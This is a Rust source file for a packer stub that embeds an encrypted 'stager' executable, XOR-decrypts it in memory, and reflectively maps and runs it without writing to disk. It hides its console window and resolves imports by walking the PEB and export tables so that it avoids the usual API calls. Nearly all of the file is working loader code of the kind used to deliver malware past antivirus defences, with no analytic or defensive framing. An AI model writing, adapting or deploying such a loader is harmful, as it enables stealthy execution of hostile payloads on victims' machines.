#![cfg_attr(not(debug_assertions), windows_subsystem = "windows")]
#![allow(unused)]

fn main() {
    #[cfg(feature = "packer-stub")]
    run();
}

#[cfg(feature = "packer-stub")]
fn run() {
    const PACKED: &[u8] = include_bytes!(env!("DM_STAGER_PATH"));
    if PACKED.len() < 5 { return; }

    // Decrypt in-memory
    let key = [PACKED[0], PACKED[1], PACKED[2], PACKED[3]];
    let dec: Vec<u8> = PACKED[4..]
        .iter()
        .enumerate()
        .map(|(i, &b)| b ^ key[i % 4])
        .collect();

    if dec.get(..2) != Some(b"MZ") { return; }

    // Map and execute entirely from memory — never touch disk
    unsafe { map_and_run(&dec); }
}

// ── Minimal WinAPI surface needed for in-memory PE loading ───────────────────

#[cfg(feature = "packer-stub")]
#[link(name = "kernel32")]
extern "system" {
    fn VirtualAlloc(lpAddress: *mut u8, dwSize: usize, flAllocationType: u32, flProtect: u32) -> *mut u8;
    fn VirtualFree(lpAddress: *mut u8, dwSize: usize, dwFreeType: u32) -> i32;
    fn VirtualProtect(lpAddress: *mut u8, dwSize: usize, flNewProtect: u32, lpOldProtect: *mut u32) -> i32;
    fn LoadLibraryA(lpLibFileName: *const u8) -> *mut u8;
    fn GetProcAddress(hModule: *mut u8, lpProcName: *const u8) -> *mut u8;
    fn CreateThread(
        lpThreadAttributes: *mut u8,
        dwStackSize: usize,
        lpStartAddress: *const u8,
        lpParameter: *mut u8,
        dwCreationFlags: u32,
        lpThreadId: *mut u32,
    ) -> *mut u8;
    fn WaitForSingleObject(hHandle: *mut u8, dwMilliseconds: u32) -> u32;
    fn CloseHandle(hObject: *mut u8) -> i32;
}

const MEM_COMMIT_RESERVE: u32 = 0x3000;
const PAGE_RWX:           u32 = 0x40;
const PAGE_RW:            u32 = 0x04;
const INFINITE:           u32 = 0xFFFF_FFFF;

// ── PE structures (field offsets only — no #[repr(C)] structs needed) ────────

#[cfg(feature = "packer-stub")]
struct PeInfo {
    image_base:      u64,
    size_of_image:   u32,
    size_of_headers: u32,
    ep_rva:          u32,
    import_rva:      u32,
    reloc_rva:       u32,
    reloc_size:      u32,
    sections:        Vec<(u32, u32, u32, u32)>, // (va, vs, raw_off, raw_sz)
}

#[cfg(feature = "packer-stub")]
fn parse_pe(p: &[u8]) -> Option<PeInfo> {
    if p.len() < 0x40 { return None; }
    let lfanew = u32::from_le_bytes([p[0x3C], p[0x3D], p[0x3E], p[0x3F]]) as usize;
    if p.len() < lfanew + 4 { return None; }
    if &p[lfanew..lfanew+4] != b"PE\0\0" { return None; }
    let fh     = lfanew + 4;
    let nsec   = u16::from_le_bytes([p[fh+2],  p[fh+3]])  as usize;
    let optsz  = u16::from_le_bytes([p[fh+16], p[fh+17]]) as usize;
    let oh     = fh + 20;
    if p.len() < oh + optsz { return None; }
    if u16::from_le_bytes([p[oh], p[oh+1]]) != 0x020B { return None; } // PE32+ only

    let ep_rva     = u32::from_le_bytes([p[oh+16], p[oh+17], p[oh+18], p[oh+19]]);
    let image_base = u64::from_le_bytes(p[oh+24..oh+32].try_into().ok()?);
    let sz_image   = u32::from_le_bytes([p[oh+56], p[oh+57], p[oh+58], p[oh+59]]);
    let sz_hdrs    = u32::from_le_bytes([p[oh+60], p[oh+61], p[oh+62], p[oh+63]]);
    let num_dirs   = u32::from_le_bytes([p[oh+108], p[oh+109], p[oh+110], p[oh+111]]) as usize;

    let dd = oh + 112;
    let import_rva = if num_dirs > 1 && p.len() >= dd + 16 {
        u32::from_le_bytes([p[dd+8], p[dd+9], p[dd+10], p[dd+11]])
    } else { 0 };
    let (reloc_rva, reloc_size) = if num_dirs > 5 && p.len() >= dd + 48 {
        (
            u32::from_le_bytes([p[dd+40], p[dd+41], p[dd+42], p[dd+43]]),
            u32::from_le_bytes([p[dd+44], p[dd+45], p[dd+46], p[dd+47]]),
        )
    } else { (0, 0) };

    let sh = oh + optsz;
    let mut sections = Vec::with_capacity(nsec);
    for i in 0..nsec {
        let s = sh + i * 40;
        if p.len() < s + 40 { break; }
        let va      = u32::from_le_bytes([p[s+12], p[s+13], p[s+14], p[s+15]]);
        let vs      = u32::from_le_bytes([p[s+8],  p[s+9],  p[s+10], p[s+11]]);
        let raw_off = u32::from_le_bytes([p[s+20], p[s+21], p[s+22], p[s+23]]);
        let raw_sz  = u32::from_le_bytes([p[s+16], p[s+17], p[s+18], p[s+19]]);
        sections.push((va, vs, raw_off, raw_sz));
    }

    Some(PeInfo { image_base, size_of_image: sz_image, size_of_headers: sz_hdrs,
                  ep_rva, import_rva, reloc_rva, reloc_size, sections })
}

// ── PEB walk: find loaded module base without calling GetModuleHandle ─────────

#[cfg(feature = "packer-stub")]
#[cfg(target_arch = "x86_64")]
unsafe fn peb_find_module(name: &[u8]) -> usize {
    let peb: usize;
    core::arch::asm!("mov {:r}, gs:[0x60]", out(reg) peb, options(nostack, nomem));
    let ldr       = *((peb + 0x18) as *const usize);
    let list_head = ldr + 0x20;
    let mut cur   = *(list_head as *const usize);
    while cur != list_head {
        let e        = cur as *const u8;
        let dll_base = *(e.add(0x20) as *const usize);
        let bdn_len  = *(e.add(0x48) as *const u16) as usize;
        let bdn_buf  = *(e.add(0x50) as *const usize) as *const u16;
        if dll_base != 0 && !bdn_buf.is_null() && bdn_len == name.len() * 2 {
            let mut ok = true;
            for i in 0..name.len() {
                if (*bdn_buf.add(i) as u8).to_ascii_lowercase() != name[i].to_ascii_lowercase() {
                    ok = false; break;
                }
            }
            if ok { return dll_base; }
        }
        cur = *(e as *const usize);
    }
    0
}

// ── Export walk: find function without calling GetProcAddress ─────────────────

#[cfg(feature = "packer-stub")]
unsafe fn export_find(base: usize, fn_name: &[u8]) -> usize {
    let p = base as *const u8;
    if *(p as *const u16) != 0x5A4D { return 0; }
    let lfanew  = *(p.add(0x3C) as *const u32) as usize;
    if *(p.add(lfanew) as *const u32) != 0x4550 { return 0; }
    let opt     = lfanew + 24;
    let exp_rva = *(p.add(opt + 96) as *const u32) as usize; // DataDirectory[0].VirtualAddress
    let exp_sz  = *(p.add(opt + 100) as *const u32) as usize;
    if exp_rva == 0 { return 0; }
    let ed        = p.add(exp_rva);
    let num_names = *(ed.add(0x18) as *const u32) as usize;
    let names_rva = *(ed.add(0x20) as *const u32) as usize;
    let ords_rva  = *(ed.add(0x24) as *const u32) as usize;
    let funcs_rva = *(ed.add(0x1C) as *const u32) as usize;
    let names     = p.add(names_rva) as *const u32;
    let ords      = p.add(ords_rva)  as *const u16;
    let funcs     = p.add(funcs_rva) as *const u32;
    for i in 0..num_names {
        let nptr = p.add(*names.add(i) as usize);
        let mut nlen = 0usize;
        while *nptr.add(nlen) != 0 { nlen += 1; }
        if nlen == fn_name.len() {
            let mut ok = true;
            for j in 0..nlen { if *nptr.add(j) != fn_name[j] { ok = false; break; } }
            if ok {
                let ord  = *ords.add(i) as usize;
                let rva  = *funcs.add(ord) as usize;
                if rva != 0 && !(rva >= exp_rva && rva < exp_rva + exp_sz) {
                    return base + rva;
                }
            }
        }
    }
    0
}

// ── Base relocation ───────────────────────────────────────────────────────────

#[cfg(feature = "packer-stub")]
unsafe fn apply_relocs(base: *mut u8, reloc_rva: u32, reloc_size: u32, sz_image: u32, delta: i64) {
    let mut off = reloc_rva as usize;
    let end = off + reloc_size as usize;
    while off + 8 <= end && off + 8 <= sz_image as usize {
        let page_rva   = (base.add(off)     as *const u32).read_unaligned();
        let block_size = (base.add(off + 4) as *const u32).read_unaligned() as usize;
        if block_size < 8 { break; }
        let n = (block_size - 8) / 2;
        for i in 0..n {
            let eo = off + 8 + i * 2;
            if eo + 2 > sz_image as usize { break; }
            let entry = (base.add(eo) as *const u16).read_unaligned();
            if entry >> 12 == 10 { // IMAGE_REL_BASED_DIR64
                let target = base.add(page_rva as usize + (entry & 0x0FFF) as usize) as *mut i64;
                *target = (*target).wrapping_add(delta);
            }
        }
        off += block_size;
    }
}

// ── IAT resolution ────────────────────────────────────────────────────────────

#[cfg(feature = "packer-stub")]
unsafe fn resolve_iat(base: *mut u8, import_rva: u32) {
    if import_rva == 0 { return; }
    let mut desc_off = import_rva as usize;
    loop {
        let dll_name_rva = (base.add(desc_off + 12) as *const u32).read_unaligned();
        if dll_name_rva == 0 { break; }

        let dll_name_ptr = base.add(dll_name_rva as usize) as *const u8;
        let mut dlen = 0usize;
        while *dll_name_ptr.add(dlen) != 0 { dlen += 1; }
        let dll_name_bytes = core::slice::from_raw_parts(dll_name_ptr, dlen);

        // Try PEB walk first, fall back to LoadLibraryA
        #[cfg(target_arch = "x86_64")]
        let hmod = {
            let m = peb_find_module(dll_name_bytes);
            if m != 0 { m } else { LoadLibraryA(dll_name_ptr) as usize }
        };
        #[cfg(not(target_arch = "x86_64"))]
        let hmod = LoadLibraryA(dll_name_ptr) as usize;

        if hmod != 0 {
            let oft_rva = (base.add(desc_off) as *const u32).read_unaligned();
            let ft_rva  = (base.add(desc_off + 16) as *const u32).read_unaligned();
            let oft_rva = if oft_rva != 0 { oft_rva } else { ft_rva };
            let mut oft = base.add(oft_rva as usize) as *const u64;
            let mut ft  = base.add(ft_rva  as usize) as *mut   u64;
            loop {
                let thunk = *oft;
                if thunk == 0 { break; }
                let fn_addr: usize = if thunk >> 63 != 0 {
                    let ord = (thunk & 0xFFFF) as usize;
                    // ordinal import: use GetProcAddress (ord, not name)
                    GetProcAddress(hmod as *mut u8, ord as *const u8) as usize
                } else {
                    let name_ptr = base.add((thunk as u32 & 0x7FFF_FFFF) as usize + 2) as *const u8;
                    let mut nlen = 0usize;
                    while *name_ptr.add(nlen) != 0 { nlen += 1; }
                    let name_bytes = core::slice::from_raw_parts(name_ptr, nlen);
                    let addr = export_find(hmod, name_bytes);
                    if addr != 0 { addr } else {
                        GetProcAddress(hmod as *mut u8, name_ptr) as usize
                    }
                };
                if fn_addr != 0 { *ft = fn_addr as u64; }
                oft = oft.add(1);
                ft  = ft.add(1);
            }
        }
        desc_off += 20; // sizeof IMAGE_IMPORT_DESCRIPTOR
    }
}

// ── Map PE and run entry point in a new thread ────────────────────────────────

#[cfg(feature = "packer-stub")]
unsafe fn map_and_run(pe: &[u8]) {
    let info = match parse_pe(pe) {
        Some(i) => i,
        None => return,
    };

    // Allocate RWX memory for the image
    let base = VirtualAlloc(
        core::ptr::null_mut(),
        info.size_of_image as usize,
        MEM_COMMIT_RESERVE,
        PAGE_RWX,
    );
    if base.is_null() { return; }

    // Copy headers
    let hdr_len = info.size_of_headers as usize;
    core::ptr::copy_nonoverlapping(pe.as_ptr(), base, hdr_len.min(pe.len()));

    // Copy sections
    for (va, _vs, raw_off, raw_sz) in &info.sections {
        if *raw_sz == 0 { continue; }
        let src_end = *raw_off as usize + *raw_sz as usize;
        if src_end > pe.len() { continue; }
        core::ptr::copy_nonoverlapping(
            pe.as_ptr().add(*raw_off as usize),
            base.add(*va as usize),
            *raw_sz as usize,
        );
    }

    // Apply base relocations
    let delta = base as i64 - info.image_base as i64;
    if delta != 0 && info.reloc_rva != 0 {
        apply_relocs(base, info.reloc_rva, info.reloc_size, info.size_of_image, delta);
    }

    // Resolve imports
    resolve_iat(base, info.import_rva);

    // Entry point
    let ep = base.add(info.ep_rva as usize);

    // Run in a new thread so the stub's stack frame is separate
    let h = CreateThread(
        core::ptr::null_mut(),
        0,
        ep,
        core::ptr::null_mut(),
        0,
        core::ptr::null_mut(),
    );
    if !h.is_null() {
        WaitForSingleObject(h, INFINITE);
        CloseHandle(h);
    }
}
